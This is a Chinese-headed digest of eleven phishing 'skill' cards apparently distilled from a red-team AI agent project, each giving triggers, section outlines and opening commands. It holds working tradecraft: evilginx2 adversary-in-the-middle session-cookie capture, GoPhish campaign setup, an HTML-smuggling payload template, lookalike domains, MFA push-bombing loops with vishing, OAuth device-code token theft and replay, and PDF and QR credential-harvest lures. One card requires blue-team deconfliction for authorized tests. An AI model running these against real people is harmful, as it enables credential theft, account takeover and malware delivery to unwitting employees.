# Decepticon 战术层 · phisher（11 张）

> 蒸馏自 BitterSecurity/Decepticon `skills/` 目录。每节保留触发条件、章节骨架与首条可执行命令。


## evilginx2-proxy
**用途**: >
**触发词**: evilginx2, mfa bypass, session cookie capture, reverse proxy phishing, phishlet, adversary in the middle, aitm
**章节**: Prerequisites | Deploy | Authoring a phishlet (when none ships for the target) | Capture + replay | Evidence | OPSEC
```bash
# DNS + cert: evilginx manages Let's Encrypt automatically
evilginx2 -p /opt/evilginx/phishlets
# in the evilginx console:
config domain login.acme-portal.example
config ipv4 <sandbox-ip>
phishlets hostname o365 login.acme-portal.example
phishlets enable o365
lures create o365
lures get-url 0          # -> the link you put in the GoPhish email
```
```bash
# evilginx console: list captured sessions
sessions
sessions <id>            # shows username, password, and the tokens (cookie JSON)
```
<!-- src: standard/phisher/evilginx2-proxy/SKILL.md · 2684B -->

## gophish-campaign
**用途**: >
**触发词**: gophish, phishing campaign, email template, landing page, campaign tracking, credential harvest landing
**章节**: Prerequisites | Flow (REST API) | Evidence | OPSEC / failsafe
```bash
API=https://127.0.0.1:3333/api
H="Authorization: Bearer $GOPHISH_API_KEY"
# 1. Sending profile (SMTP)
curl -sk -H "$H" -H 'Content-Type: application/json' $API/smtp/ -d '{
  "name":"eng-smtp","host":"smtp.lure-domain.example:587",
  "from_address":"it-support@lure-domain.example",
  "username":"...","password":"...","ignore_cert_errors":true}'
# 2. Target group (from plan/phisher/pretext.md shortlist)
curl -sk -H "$H" -H 'Content-Type: application/json' $API/groups/ -d '{
  "name":"wave1","targets":[{"email":"alice@acme.example","first_name":"Alice","last_name":"R"}]}'
```
<!-- src: standard/phisher/gophish-campaign/SKILL.md · 3055B -->

## html-smuggling-lure
**用途**: HTML smuggling payloads for initial access — embed base64-encoded binaries inside an HTML attachment that reconstructs and auto-downloads the file client-side via JavaScript Blob, bypassing email gateway and proxy file-type inspection.
**触发词**: html smuggling blob javascript base64 iso zip msi initial access email attachment bypass gateway proxy file download t1027.006
**章节**: Prerequisites | Quick Reference | MITRE ATT&CK Mapping | 1. Basic HTML Smuggling Template | 2. Generator Script | 3. Obfuscation Layers | 3a. XOR + base64 | 3b. Chunked Reassembly | 3c. Fetch from External URL | 4. Payload File Type Selection | 5. Delivery via GoPhish | OPSEC | Tools & Resources | Detection Signatures
```bash
# Encode payload to base64
base64 -w0 /workspace/payload.iso > /workspace/payload.b64
# Generate the HTML smuggling page
python3 /workspace/gen_smuggle.py \
  --payload /workspace/payload.b64 \
  --filename "Report.iso" \
  --mimetype "application/octet-stream" \
  --output /workspace/smuggle.html
# Deliver via GoPhish as an attachment
curl -sk -H "Authorization: Bearer $GOPHISH_API_KEY" \
```
```html
<!DOCTYPE html>
<html>
<head><title>Secure Document</title></head>
<body>
<p>Your document is downloading...</p>
<script>
// Base64 payload — replace with actual encoded content
var b64 = "<BASE64_PAYLOAD>";
var fname = "<FILENAME>";    // e.g. "Report.iso"
var mtype = "application/octet-stream";
```
<!-- src: standard/phisher/html-smuggling-lure/SKILL.md · 10385B -->

## lookalike-domain
**用途**: >
**触发词**: lookalike domain, punycode, typosquat domain, idn homograph, phishing infrastructure, dns spf dkim dmarc, tls acme for lure
**章节**: Choose the name | DNS | TLS | Verify before sending | Evidence | Failsafe
```bash
python3 - <<'PY'
import idna
print(idna.encode("аcme.example").decode())   # punycode (xn--...)
PY
```
```
A     @            <sandbox-ip>
A     login        <sandbox-ip>
MX    @            10 mail.<lookalike>.
TXT   @            "v=spf1 a mx ip4:<sandbox-ip> -all"
TXT   default._domainkey  "v=DKIM1; k=rsa; p=<pubkey>"
TXT   _dmarc       "v=DMARC1; p=none; rua=mailto:dmarc@<lookalike>"
```
<!-- src: standard/phisher/lookalike-domain/SKILL.md · 2524B -->

## lure-deconfliction
**用途**: Mandatory out-of-band handshake with the blue-team contact BEFORE any phishing campaign sends. Skipping this is a critical RoE violation - the engagement has no legal coverage for unannounced phishing of real employees.
**触发词**: send phishing campaign, launch lure, evilginx2 lure activation, oauth device-code attack
**章节**: Why this is mandatory | Inputs you need | Required acknowledgment metadata | Required acknowledgment evidence | Campaign RT-2026-0142 / gophish-id-12 | Send authorization constraints | ZFP
```json
{
  "escalation_contacts": {
    "blue_team_contact": {
      "name": "...",
      "channel": "signal:@user / email: addr / phone: +...",
      "available": "Mon-Fri 09:00-18:00 KST",
      "ack_method": "signal_message | email_reply | voice_confirm"
    }
  },
  "engagement_id": "RT-2026-0142"
```
```
Subject: [DECEPTICON RT-2026-0142] Phishing campaign deconfliction
Engagement: RT-2026-0142
Campaign id: <gophish-campaign-id-or-evilginx-phishlet>
Send window: 2026-05-27 14:00 - 16:00 KST
Target count: <N> users
Target population: <description, e.g. "all @engineering of acme.com">
Pretext class: <internal_it_password_reset | external_invoice | shared_doc | ...>
Lure URL: https://login.acme-portal.example/
Lure domain registration: 2026-05-26 (lookalike of acme.com)
Opt-out URL (in every lure): https://decepticon.example/optout/RT-2026-0142
```
<!-- src: standard/phisher/lure-deconfliction/SKILL.md · 3769B -->

## mfa-fatigue-social
**用途**: MFA fatigue (push-bombing) combined with help-desk impersonation — overwhelm the target with repeated MFA push notifications and then social-engineer them into approving via a vishing call posing as IT support.
**触发词**: mfa fatigue push bombing push notification help desk impersonation vishing social engineering sim swap valid accounts mfa bypass t1621
**章节**: Prerequisites | Quick Reference | MITRE ATT&CK Mapping | 1. MFA Push-Bombing Automation | 1a. Microsoft Entra ID (Azure AD) | 1b. Okta | 1c. Duo | 2. Timing Strategy | 3. Help-Desk Impersonation (Vishing) | Call Script | Script Variants | Caller ID Spoofing | 4. Number-Matching Bypass | 5. SIM-Swap Coordination (SMS MFA Bypass)
```bash
# Trigger MFA push via OAuth — Microsoft Entra example
curl -s -X POST "https://login.microsoftonline.com/<TENANT_ID>/oauth2/v2.0/token" \
  -d "client_id=<APP_ID>&scope=https://graph.microsoft.com/.default" \
  -d "grant_type=password&username=<USER>&password=<PASS>"
# Automated push loop (controlled cadence)
for i in $(seq 1 <COUNT>); do
  curl -s -X POST "https://login.microsoftonline.com/<TENANT_ID>/oauth2/v2.0/token" \
    -d "client_id=<APP_ID>&scope=https://graph.microsoft.com/.default" \
    -d "grant_type=password&username=<USER>&password=<PASS>" \
    -o /dev/null
```
```python
import requests
import time
TENANT = "<TENANT_ID>"
CLIENT_ID = "1b730954-1685-4b74-9bfd-dac224a7b894"  # Azure AD PowerShell
TOKEN_URL = f"https://login.microsoftonline.com/{TENANT}/oauth2/v2.0/token"
USERNAME = "<TARGET_EMAIL>"
PASSWORD = "<TARGET_PASSWORD>"
def trigger_push():
    resp = requests.post(TOKEN_URL, data={
        "client_id": CLIENT_ID,
```
<!-- src: standard/phisher/mfa-fatigue-social/SKILL.md · 11665B -->

## o365-credential-harvest
**用途**: >
**触发词**: o365 phishing, entra id, oauth device code, token replay, tokentactics, microsoft 365 credential harvest, illicit consent
**章节**: Device-code flow | Token replay (TokenTactics pattern) | Validate | Evidence | RoE / OPSEC
```bash
TENANT=common
CLIENT=d3590ed6-52b3-4102-aeff-aad2292ab01c   # Office client id (example)
# 1. request a device code
curl -s https://login.microsoftonline.com/$TENANT/oauth2/v2.0/devicecode \
  -d "client_id=$CLIENT&scope=https://graph.microsoft.com/.default offline_access" | tee dc.json
# -> user_code + verification_uri go into the lure ("enter this code at ...")
# 2. poll for the token after the victim signs in
DC=$(jq -r .device_code dc.json)
curl -s https://login.microsoftonline.com/$TENANT/oauth2/v2.0/token \
  -d "grant_type=urn:ietf:params:oauth:grant-type:device_code&client_id=$CLIENT&device_code=$DC"
```
```bash
RT=<captured-refresh-token>
curl -s https://login.microsoftonline.com/common/oauth2/v2.0/token \
  -d "grant_type=refresh_token&client_id=$CLIENT&refresh_token=$RT&scope=https://graph.microsoft.com/.default"
# use the returned access_token: Authorization: Bearer <token> against graph.microsoft.com
```
<!-- src: standard/phisher/o365-credential-harvest/SKILL.md · 2857B -->

## pdf-credential-harvest
**用途**: Weaponized PDF attachments that redirect victims to fake authentication portals (SharePoint, M365, Google Workspace) — no exploit, no macro, just a convincing document with embedded links to a credential-capture page.
**触发词**: pdf phishing credential harvest sharepoint m365 google workspace fake login portal attachment lure fpdf reportlab pdf link
**章节**: Prerequisites | Quick Reference | MITRE ATT&CK Mapping | 1. SharePoint-Themed PDF | 2. M365 Voicemail-Themed PDF | 3. Full-Page Click Overlay | 4. Credential-Capture Landing Page | 5. GoPhish Email Template with PDF Attachment | OPSEC | Tools & Resources | Detection Signatures | Error Handling & Edge Cases | Decision Gate | Evidence
```bash
# Generate a SharePoint-themed PDF with harvest link
python3 /workspace/gen_pdf_lure.py \
  --template sharepoint \
  --url "https://login.<LURE_DOMAIN>/auth?id={{.RId}}" \
  --output /workspace/SharedDocument.pdf
# Strip metadata
exiftool -all= /workspace/SharedDocument.pdf
# Upload to GoPhish as email attachment
curl -sk -H "Authorization: Bearer $GOPHISH_API_KEY" \
  -H 'Content-Type: application/json' \
```
```python
from fpdf import FPDF
class SharePointPDF(FPDF):
    def header(self):
        self.set_fill_color(0, 120, 212)  # Microsoft blue
        self.rect(0, 0, 210, 45, 'F')
        self.set_font("Helvetica", "B", 18)
        self.set_text_color(255, 255, 255)
        self.set_y(12)
        self.cell(0, 10, "SharePoint", align="C")
HARVEST = "https://login.<LURE_DOMAIN>/auth?id=<TRACKING_ID>"
```
<!-- src: standard/phisher/pdf-credential-harvest/SKILL.md · 9946B -->

## phisher-specialist-methods
**用途**: Evidence-led phisher technical methods and evidence interpretation for the relevant environment.
**触发词**: phisher investigation methodology technical evidence handoff
**章节**: Campaign artifact inspection | Attribution of observed events
<!-- src: standard/phisher/specialist-methods/SKILL.md · 1744B -->

## pretext-engineering
**用途**: >
**触发词**: pretext, lure design, target shortlist, phishing scenario, osint for phishing, sender persona, spearphishing
**章节**: Inputs | Build the pretext | Target shortlist | Forbidden lure patterns | Output
<!-- src: standard/phisher/pretext-engineering/SKILL.md · 2585B -->

## quishing
**用途**: QR-code phishing (Quishing) — generate QR lures embedding credential-harvest URLs, embed in PDF or email bodies, bypass email gateway URL scanners that cannot parse QR image payloads.
**触发词**: quishing qr code phishing qr lure credential harvest bypass url scanner qr pdf email attachment evilqr gophish qr
**章节**: Prerequisites | Quick Reference | MITRE ATT&CK Mapping | 1. QR Code Generation | 2. Embedding in PDF | 3. Embedding in Email Body (Inline Image) | 4. Credential-Harvest Landing Page | 5. EvilQR — Dynamic QR with URL Rotation | OPSEC | Tools & Resources | Detection Signatures | Error Handling & Edge Cases | Decision Gate | Evidence
```bash
# Generate a basic QR code pointing at the harvest URL
python3 -c "
import qrcode
img = qrcode.make('https://login.<LURE_DOMAIN>/auth?id={{.RId}}')
img.save('/tmp/qr_lure.png')
"
# Generate with branding (logo overlay, colours)
python3 << 'PYEOF'
import qrcode
from qrcode.image.styledpil import StyledPilImage
```
```python
import qrcode
HARVEST_URL = "https://login.<LURE_DOMAIN>/auth?id=<TRACKING_ID>"
qr = qrcode.QRCode(
    version=None,           # auto-size
    error_correction=qrcode.constants.ERROR_CORRECT_H,
    box_size=10,
    border=4,
)
qr.add_data(HARVEST_URL)
qr.make(fit=True)
```
<!-- src: standard/phisher/quishing/SKILL.md · 9123B -->